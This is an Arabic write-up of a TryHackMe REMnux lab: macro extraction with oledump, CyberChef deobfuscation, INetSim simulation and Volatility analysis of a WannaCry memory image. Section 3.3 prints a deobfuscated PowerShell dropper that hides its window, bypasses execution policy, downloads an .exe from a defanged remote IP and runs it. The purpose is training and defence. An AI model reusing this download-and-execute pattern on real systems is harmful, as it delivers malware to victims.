<div dir="rtl">

# لاب تحليل Malware على REMnux: Macro Dropper و INetSim و Memory Forensics لـ WannaCry

🌐 **اللغة:** [English](README.md) | العربية

> **تنبيه:** ده توثيق لاب موجّه على TryHackMe ("REMnux: Getting Started")، اتعمل في بيئة معزولة وبملفات عينة جاهزة من الروم. الـ URL والـ IP الموجودين هنا هما مؤشرات اختراق (IOCs) من عينة اللاب، وكاتبهم بصيغة **defanged**. ما تجربش الأساليب دي على أي سيستم مش بتاعك أو معاكش إذن كتابي. الـ flag وإجابات الأسئلة بتاعة الروم مش موجودين هنا عن قصد.

---

## 1. الهدف

أتدرب على أول خطوات تحليل الـ malware على REMnux (توزيعة لينكس متخصصة في الـ reverse engineering):

1. أفحص ملف Office مشبوه وأطلّع منه الـ VBA macro (`oledump.py`).
2. أفك تشفير/تعمية أمر PowerShell جوه الماكرو (CyberChef).
3. أحاكي خدمات الإنترنت بأمان علشان أراقب سلوك الـ malware من غير اتصال حقيقي (INetSim).
4. أفحص Memory dump لويندوز متصاب بـ WannaCry باستخدام Volatility 3.

## 2. بيئة اللاب

| العنصر | القيمة |
|---|---|
| المنصة | TryHackMe (AttackBox + REMnux VM على المتصفح) |
| نظام التحليل | REMnux (مبني على Ubuntu) |
| العينات | `agenttesla.xlsm` (ملف Excel فيه macro)، و`Wcry_memory_image` (ملف `wcry.mem`) |
| الأدوات | `oledump.py`, CyberChef, INetSim, `wget`, Volatility 3 (`vol3`)، و`strings` |
| الشبكة | شبكة لاب معزولة، من غير اتصال ببنية malware حقيقية |

## 3. الجزء الأول: استخراج الـ macro من ملف Excel

### 3.1 عرض الـ OLE streams

جربت `oledump` الأول (command not found)، وبعدين `oledump.py` بس غلطت في اسم الملف (`.xslm` بدل `.xlsm`) فطلع `Error: ... is not a file`. بعد ما راجعت بـ `ls` وصلحت الاسم:

```bash
oledump.py agenttesla.xlsm
```

الأمر عرض الـ streams اللي جوه `xl/vbaProject.bin`. الـ streams **A3** (`VBA/Sheet1`) و**A4** (`VBA/ThisWorkbook`) متعلّم عليهم إنهم macros، والـ A4 عليه حرف `M` كبير، ودي في مخرجات `oledump` معناها إن الـ stream فيه كود macro حقيقي.

![oledump stream list](images/01-oledump-streams.png)

### 3.2 تفريغ الـ stream وفك الضغط

```bash
oledump.py agenttesla.xlsm -s 4                  # البايتات الخام للـ stream رقم 4
oledump.py agenttesla.xlsm -s 4 --vbadecompress  # كود VBA مقروء
```

الـ `-s` بيختار stream واحد. الـ dump الخام مضغوط، فاحتجت `--vbadecompress` علشان أقرا الكود.

![Decompressed VBA macro](images/03-vba-macro-decompressed.png)

الماكرو بيعمل إيه (من الكود بعد فك الضغط):

- بيشتغل لوحده من `Private Sub Workbook_Open()`، يعني أول ما الـ workbook يتفتح.
- بيبني string اسمه `Sqtnew` مليان رموز `*` و`^` زيادة.
- بيشيلهم بـ `Replace(...)` مرتين، وبيعمل object من `WScript.Shell`، وبينفذ الـ string النضيف بـ `.Exec(...)`.

الـ `*` والـ `^` دول obfuscation بسيط. بيقطّعوا كلمات زي `powershell` و`Invoke-WebRequest` علشان الـ string matching العادي ما يلقطهاش.

### 3.3 فك التعمية بـ CyberChef

استخدمت عمليتين **Find / Replace** في CyberChef (واحدة لـ `*` وواحدة لـ `^`، simple string وبدون replacement) علشان أعمل نفس اللي الماكرو بيعمله:

![CyberChef deobfuscation](images/02-cyberchef-deobfuscation.png)

النتيجة:

```powershell
powershell -WindowStyle hidden -executionpolicy bypass;
$TempFile = [IO.Path]::GetTempFileName() | Rename-Item -NewName { $_ -replace 'tmp$', 'exe' } -PassThru;
Invoke-WebRequest -Uri "hxxp://193[.]203[.]203[.]67/rt/Doc-3737122pdf[.]exe" -OutFile $TempFile;
Start-Process $TempFile;
```

### 3.4 قراءة أمر الـ PowerShell

| الجزء | معناه |
|---|---|
| `-WindowStyle hidden` | الشباك مش بيظهر للمستخدم |
| `-executionpolicy bypass` | بيتجاهل execution policy بتاعة PowerShell في التشغيلة دي |
| `GetTempFileName()` + `Rename-Item ... 'tmp$' → 'exe'` | بيعمل temp file وبيغيّر امتداده لـ `.exe` |
| `Invoke-WebRequest -Uri ... -OutFile $TempFile` | بينزّل الـ payload في الملف ده |
| `Start-Process $TempFile` | بيشغّل الملف اللي نزل |

**السلسلة:** فتح الـ workbook ← الماكرو يشتغل ← PowerShell مخفي ← تنزيل ملف من IP بعيد ← تشغيله. اسم الـ payload `Doc-3737122pdf.exe` متعمل علشان يبان إنه مستند.

### 3.5 ملف تاني: `possible_malicious.docx`

الروم بتكرر نفس الخطوات على ملف Word. شغّل `oledump.py` عليه، وعدّ الـ streams اللي بتظهر، وابحث عن الـ stream المعلّم بحرف `M`. الطريقة نفسها زي حالة Excel، بس الـ container هو اللي بيتغير (`.docx` بدل `.xlsm`).

## 4. الجزء التاني: محاكاة الإنترنت بـ INetSim

الـ INetSim بيعمل خدمات إنترنت وهمية (DNS و HTTP/S و FTP و SMTP و POP3) علشان أقدر أراقب الـ malware اللي بيحاول يتصل بسيرفر من غير ما يوصل لإنترنت حقيقي، وكل request بيتسجل.

**خطوة الإعداد في الروم:** INetSim بييجي والـ `dns_default_ip` متعلّق عليه comment (`#dns_default_ip 0.0.0.0`). الروم بتخليك تشيل الـ comment وتحط IP جهاز REMnux نفسه في `/etc/inetsim/inetsim.conf` علشان ردود الـ DNS الوهمية تشاور على السيميوليتر، وبعدين تشغّله بـ `sudo inetsim`. ولما تفتح IP الـ REMnux بـ HTTPS من الـ AttackBox هتشوف صفحة INetSim الوهمية (بعد قبول تحذير الشهادة).

في تشغيلتي، INetSim بدأ كده:

- أغلب الخدمات اشتغلت (DNS 53 و FTP 21 و SMTP 25/465 و POP3 110/995 و FTPS 990 و HTTPS 443).
- خدمة `http_80_tcp` **فشلت**، وظهر تحذير إن UDP socket "already in use".
- بما إن الـ HTTPS على 443 شغال، استخدمته في التجربة.

![INetSim started, http_80 failed](images/04-inetsim-started.png)

علشان أحاكي malware بينزّل ملف تاني (second stage)، طلبت ملفات من السيرفر الوهمي بـ `wget` (ملف شبه سكريبت وملف نصي). الـ INetSim بيستخدم شهادة self-signed (CN `inetsim.org`) فلازم `--no-check-certificate`:

```bash
sudo wget https://<REMNUX_IP>/second_payload.ps1 --no-check-certificate
```

### 4.1 قراءة تقرير INetSim

قراءة التقرير بالـ user العادي رجّعت `Permission denied`، فدخلت root بـ `sudo -i`:

```bash
cat /var/log/inetsim/report/report.<SESSION_ID>.txt
```

التقرير سجّل كل request بالوقت والبروتوكول والـ method (`GET`) والـ URL والملف الوهمي اللي INetSim رجّعه من `/var/lib/inetsim/http/fakefiles/`. ده نفس نوع الدليل اللي المحلل بيستخدمه علشان يعرف العينة حاولت تنزّل إيه.

![INetSim report](images/05-inetsim-report.png)

## 5. الجزء التالت: Memory Forensics بـ Volatility 3

الروم قدّمت memory image من جهاز ويندوز متصاب بـ WannaCry. شغّلت Volatility 3 عليه (`vol3 -f wcry.mem <plugin>`). الـ plugins اللي اتغطّت في الروم:

| الـ Plugin | بيعمل إيه |
|---|---|
| `windows.pslist.PsList` | يعرض الـ processes الشغالة |
| `windows.pstree.PsTree` | يعرض الـ processes كشجرة (parent/child) |
| `windows.psscan.PsScan` | يمسح الميموري ويدوّر على process structures، منها المخفي أو اللي انتهى |
| `windows.cmdline.CmdLine` | الـ command line بتاع كل process |
| `windows.filescan.FileScan` | ملفات موجودة في الميموري |
| `windows.dlllist.DllList` | الـ DLLs اللي كل process حمّلها |
| `windows.malfind.Malfind` | مناطق في الميموري شكلها كود محقون (injected) |

### 5.1 شجرة الـ processes

في مخرجات `PsTree`، ظهر `@WanaDecryptor@.exe` (PID 740) كـ child لـ `tasksche.exe` (PID 1940)، واللي هو نفسه child لـ `explorer.exe` (PID 1636). تسلسل غريب زي ده هو بالظبط اللي عرض الشجرة بيكشفه.

### 5.2 Malfind

```bash
vol3 -f wcry.mem windows.malfind.Malfind
```

الـ `Malfind` بيدوّر على مناطق ميموري ليها صلاحيات مشبوهة (زي `PAGE_EXECUTE_READWRITE` ومن غير ملف وراها). في مخرجاتي، العملية `csrss.exe` (وهي عملية سيستم عادية في ويندوز) ظهرت فيها منطقة كده، ومعاها hex dump وdisassembly للمنطقة.

![PsTree and Malfind](images/06-volatility-pstree-malfind.png)

### 5.3 DLL list

```bash
vol3 -f wcry.mem windows.dlllist.DllList
```

مخرجات `DllList` وضّحت الـ DLLs اللي حمّلها `@WanaDecryptor@.exe` ومسار الملف التنفيذي نفسه على الديسك، وهو فولدر اسمه عشوائي جوه `C:\Intel\`. ملف تنفيذي شغال من فولدر اسمه عشوائي بره `System32` ده red flag قوي.

![DllList](images/07-volatility-dlllist.png)

### 5.4 تجهيز الأدلة (Preprocessing) على دفعة واحدة

من الممارسات الشائعة في الـ forensics إنك تشغّل الأدوات مرة وتحفظ النتيجة في ملفات نصية علشان أي محلل يبحث فيها بسرعة. الروم بتوري طريقتين:

```bash
# شغّل كل الـ plugins واحفظ نتيجة كل واحد في ملف نصي (-q = من غير progress)
for plugin in windows.malfind.Malfind windows.psscan.PsScan windows.pstree.PsTree \
              windows.pslist.PsList windows.cmdline.CmdLine windows.filescan.FileScan \
              windows.dlllist.DllList; do
  vol3 -q -f wcry.mem $plugin > wcry.$plugin.txt
done

# استخرج 3 أنواع strings من نفس الـ memory image
strings wcry.mem        > wcry.strings.ascii.txt
strings -e l wcry.mem   > wcry.strings.unicode_little_endian.txt
strings -e b wcry.mem   > wcry.strings.unicode_big_endian.txt
```

الـ `strings` بيطلّع ASCII بشكل افتراضي، و`-e l` و`-e b` بيطلّعوا نص 16-bit (little-endian وbig-endian). ويندوز كتير بيخزّن النص 16-bit فمهم تشغّل الـ 3 أنواع.

## 6. أهم الخلاصات

1. الـ Office macros لسه طريقة توصيل شائعة. افحص الـ streams بـ `oledump.py`، وحرف `M` الكبير معناه كود macro حقيقي.
2. الـ obfuscation البسيط (`*` و`^` جوه الـ strings) سهل تشيله لما تفهم السكريبت بيعمل إيه. إعادة نفس منطق `Replace` في CyberChef أسرع من التخمين.
3. سلسلة السلوك أهم من أي string لوحده: تشغيل الماكرو تلقائي ← PowerShell مخفي مع bypass ← تنزيل لـ temp file ← تغيير الامتداد لـ `.exe` ← تشغيله.
4. INetSim بيخليك تشوف الـ malware بيطلب إيه من غير ما تدّيله إنترنت حقيقي، وتقريره دليل مفيد.
5. احفظ مخرجات الأدوات في ملفات (حلقة `for` على الـ plugins + `strings`) علشان الأدلة تبقى قابلة للبحث قبل التحليل العميق.
6. في الـ memory forensics قارن بين أكتر من view: `PsTree`/`PsList` للهرمية، و`Malfind` للـ injection، و`DllList` للمسارات والـ modules.

## 7. توصيات دفاعية

- **امنع أو قيّد الـ macros** اللي جاية من الإنترنت (Mark-of-the-Web) واسمح بس بالـ macros الموقّعة.
- **اكتشف Office وهو بيشغّل scripting engines**: نبّه لما `EXCEL.EXE` أو `WINWORD.EXE` يشغّل `wscript.exe` أو `cscript.exe` أو `powershell.exe`.
- **اكتشف أعلام PowerShell الخطرة** زي `-WindowStyle hidden` مع `-executionpolicy bypass`، و`Invoke-WebRequest` على IP مباشر.
- **راقب الملفات التنفيذية اللي بتتكتب في temp** وبعدين تتشغل.
- **امنع الـ IOCs** على الـ proxy/DNS/firewall وابحث عنها في الـ logs.
- **اجمع الـ memory بدري** في أي incident، لأن الـ processes والكود المحقون والـ modules ممكن تختفي بعد إعادة التشغيل.

### ربط MITRE ATT&CK (لسلسلة الـ macro)

| التقنية | الرقم |
|---|---|
| User Execution: Malicious File | T1204.002 |
| Command and Scripting Interpreter: Visual Basic | T1059.005 |
| Command and Scripting Interpreter: PowerShell | T1059.001 |
| Obfuscated Files or Information | T1027 |
| Ingress Tool Transfer | T1105 |

## 8. المؤشرات (Defanged)

| النوع | القيمة |
|---|---|
| URL | `hxxp://193[.]203[.]203[.]67/rt/Doc-3737122pdf[.]exe` |
| IP | `193[.]203[.]203[.]67` |
| اسم الملف | `Doc-3737122pdf.exe` |

## 9. اللي سبته بره

الـ flag وإجابات أسئلة الروم وعناوين الـ IP اللي اتخصصت لجلستي. السكرين شوتس اتقصّت على مخرجات الـ terminal بس.

</div>
